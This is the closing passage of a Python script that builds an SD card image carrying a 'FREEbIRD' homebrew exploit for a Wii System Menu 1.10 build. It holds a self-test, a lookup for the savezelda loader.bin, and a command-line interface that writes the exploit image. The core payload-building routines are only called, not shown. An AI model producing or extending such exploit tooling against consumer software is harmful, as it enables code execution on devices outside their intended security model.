    print(f"[2] stub2: {len(stub2)} B, field + (capstone if present) checks passed")
    # full build from the real-ish inputs: use a tiny fake loader/elf
    fake_loader = bytes(range(256)) * 76        # ~19 KiB, like loader.bin
    fake_elf = b"\x7fELF" + bytes(2000000)      # 2 MB -> must route around blob zone
    cfg = find_config(p, len(fake_loader))
    print(f"[3] find_config: {'found' if cfg else 'NONE'}  "
          f"gap={cfg['gap_sec'] if cfg else '-'} sector={cfg['sector'] if cfg else '-'} "
          f"parts={-(-len(cfg['chars'])//13) if cfg else '-'}")
    ok &= cfg is not None
    if cfg:
        verify_chain(p, cfg)
        img = build_image(p, cfg, fake_loader, fake_elf, verbose=False)
        print(f"[4] build_image: {len(img)//(1<<20)} MiB, 258 dirs + payload LFN verified, "
              f"chain resolves (READFN/ICBI/dst2)")
        ok &= True
    # cross-check against the proven v8 image
    if v8:
        d = open(v8, "rb").read()
        sig = struct.pack(">I", 0x3DC08174)
        hits = []; pos = 0
        while True:
            i = d.find(sig, pos)
            if i < 0:
                break
            hits.append(i); pos = i + 1
        print(f"[5] v8 cross-check: stub2 signature at physical sectors "
              f"{[h//SECTOR for h in hits]} (expect 3000 + 5048)")
        ok &= (3000 * SECTOR in hits) and any(h // SECTOR == 5048 for h in hits)
    print("SELF-TEST", "PASS" if ok else "FAIL")
    return ok

# ======================================================================
#  loader discovery (savezelda) + CLI
# ======================================================================
import hashlib
LOADER_SHA1 = "e79af9feff38ce2ec217efce228a888d0a7b1166"   # savezelda loader.bin

def find_loader(arg):
    from pathlib import Path
    cands = []
    if arg:
        cands.append(Path(arg))
    here = Path(__file__).resolve().parent
    cands += [here / "loader.bin", Path.cwd() / "loader.bin"]
    for c in cands:
        if c.is_file():
            return str(c)
    sys.exit("savezelda loader.bin not found. Put it beside this script or pass --loader PATH.\n"
             "(Same loader.bin as the other writin'dirdy / freebird builds; sha1 " + LOADER_SHA1 + ")")

def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Portable FREEbIRD SD image builder (System Menu 1.10 'starlight' / SESWIIFC000056).")
    ap.add_argument("--elf", help="your homebrew ELF (streamed uncapped by savezelda as BOOT.ELF)")
    ap.add_argument("--loader", nargs="?", const="", metavar="loader.bin",
                    help="savezelda loader.bin (bare --loader or omitted searches beside this script, or ./loader.bin)")
    ap.add_argument("-o", "--out", default="freebird_110_card.img", help="output image path")
    ap.add_argument("--self-test", action="store_true")
    ap.add_argument("--v8", help="known-good exploit110_v8.raw for cross-check")
    a = ap.parse_args(argv)

    if a.self_test:
        sys.exit(0 if self_test(a.v8) else 1)
    if not a.elf:
        ap.error("give your homebrew with --elf, or use --self-test")
    loader_path = find_loader(a.loader or None)
    if hashlib.sha1(open(loader_path, "rb").read()).hexdigest() != LOADER_SHA1:
        print("warning: loader.bin sha1 != the known-good savezelda loader", file=sys.stderr)
    p = STARLIGHT_110
    print(f"freebird_110: {a.elf} -> {a.out}  (loader {loader_path}, profile {p.name})")
    generate(p, loader_path, a.elf, a.out)


if __name__ == "__main__":
    main()
